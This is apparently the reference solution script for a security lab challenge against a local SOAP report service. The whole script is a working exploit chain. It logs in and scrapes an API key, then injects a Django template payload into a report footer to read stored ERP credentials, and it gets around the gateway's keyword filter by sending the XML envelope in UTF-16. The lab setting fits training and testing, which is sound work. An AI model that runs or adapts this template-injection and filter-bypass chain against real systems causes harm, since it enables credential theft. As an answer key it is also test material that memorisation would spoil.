#!/usr/bin/env python3
"""SOAP-VH-02 Report footers: an envelope in another encoding. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

ReportService v2 renders report footers as Django templates with the organisation object in the context. The
XML gateway in front of it reads the raw request as UTF-8 text and refuses {{, org, credentials and api_key. An
XML document may declare another encoding: the same envelope encoded in UTF-16 (with a byte order mark) is
read by the parser as intended, while the gateway sees every other byte as a NUL and matches nothing.
Python 3 standard library only. Exit status 0: the footer printed the ERP key; 1: a step was blocked (the
patched build stops at step 3).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

SERVICE = "/soap/v2/ReportService"
NS = "urn:nexaflow:reports:v2"
SOAP_ENV = "http://schemas.xmlsoap.org/soap/envelope/"
ERP_KEY = re.compile(r"\berp-[0-9a-f]{24}\b")
PAYLOAD = "{{ org.connectors.erp.credentials }}"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class SoapAnswer:
    """A SOAP response: the element in the Body, or its fault."""

    def __init__(self, status: int, headers, raw: bytes):
        self.status, self.headers, self.raw = status, headers, raw
        self.text = raw.decode("utf-8", "replace")
        try:
            body = ET.fromstring(raw).find(f"{{{SOAP_ENV}}}Body")
            self.element = body[0] if body is not None and len(body) else None
        except ET.ParseError:
            self.element = None

    @property
    def fault(self) -> str | None:
        if self.element is not None and self.element.tag == f"{{{SOAP_ENV}}}Fault":
            return self.element.findtext("faultstring") or ""
        return None

    def value(self, name: str) -> str | None:
        return None if self.element is None or self.fault is not None else self.element.findtext(name)


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for SOAP."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        page = self.page("/login")
        token = re.search(r'name="csrf_token" value="([^"]+)"', page).group(1)
        data = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": html.unescape(token)}).encode()
        self.opener.open(self.base + "/login", data, timeout=60).read()
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post(self, path: str, data: bytes, headers: dict) -> SoapAnswer:
        req = urllib.request.Request(self.base + path, data=data, method="POST",
                                     headers={"X-API-Key": self.key, **headers})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return SoapAnswer(resp.status, resp.headers, resp.read())
        except urllib.error.HTTPError as err:
            return SoapAnswer(err.code, err.headers, err.read())


def envelope(body: str, encoding: str = "utf-8") -> str:
    return (f'<?xml version="1.0" encoding="{encoding}"?>\n<soap:Envelope xmlns:soap="{SOAP_ENV}">'
            f"<soap:Body>{body}</soap:Body></soap:Envelope>")


def call(nf: NexaFlow, op: str, body: str, encoding: str = "utf-8") -> SoapAnswer:
    data = envelope(body, encoding.upper()).encode(encoding)        # "utf-16" writes a byte order mark first
    return nf.post(SERVICE, data, {"Content-Type": f"text/xml; charset={encoding}", "SOAPAction": f'"{NS}#{op}"'})


def footer_request(report_id: str, footer: str) -> str:
    return (f'<r:RenderFooter xmlns:r="{NS}"><reportId>{report_id}</reportId>'
            f"<footer>{html.escape(footer, quote=False)}</footer></r:RenderFooter>")


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")

    # 1. A saved report and an ordinary footer with merge tags.
    reports = call(nf, "ListReports", f'<r:ListReports xmlns:r="{NS}"/>')
    first = reports.element.find("report") if reports.fault is None else None
    if first is None:
        raise Blocked(f"step 1: no saved report ({reports.status}: {reports.fault})")
    report_id = first.findtext("id")
    legit = call(nf, "RenderFooter", footer_request(report_id, "{report.title} · {report.period} · Confidential"))
    if legit.fault is not None:
        raise Blocked(f"step 1: RenderFooter failed ({legit.status}: {legit.fault})")
    shown = re.sub("<[^>]+>", "", legit.value("footerHtml"))
    print(f"[1] report {report_id} ({first.findtext('name')}): footer {shown!r}")

    # 2. The gateway reads the request before it is parsed: the payload is refused as UTF-8, even encoded.
    for footer in (PAYLOAD, "{report.title} {org.name}"):
        r = call(nf, "RenderFooter", footer_request(report_id, footer))
        print(f"[2] UTF-8 footer {footer!r}: HTTP {r.status}, rule {r.headers.get('X-Firewall-Rule')}")
    encoded = call(nf, "RenderFooter", footer_request(report_id, "x").replace(
        "<footer>x</footer>", "<footer>&#123;&#123; &#111;rg.name }}</footer>"))
    print(f"[2] character references: HTTP {encoded.status}, rule {encoded.headers.get('X-Firewall-Rule')}")

    # 3. The same envelope in UTF-16: the gateway sees NULs between the characters, the parser reads the document.
    r = call(nf, "RenderFooter", footer_request(report_id, PAYLOAD), encoding="utf-16")
    if r.fault is not None:
        raise Blocked(f"step 3: the UTF-16 envelope was refused ({r.status}: {r.fault})")
    printed = html.unescape(r.value("footerHtml") or "")
    key = ERP_KEY.search(printed)
    if not key:
        raise Blocked(f"step 3: the footer holds no integration key ({re.sub('<[^>]+>', '', printed)[:160]!r})")
    print(f"[3] UTF-16 envelope, footer {PAYLOAD}: {re.sub('<[^>]+>', '', printed)}")
    return key.group(0)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="leo.martins")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        key = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the ERP integration key is {key}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
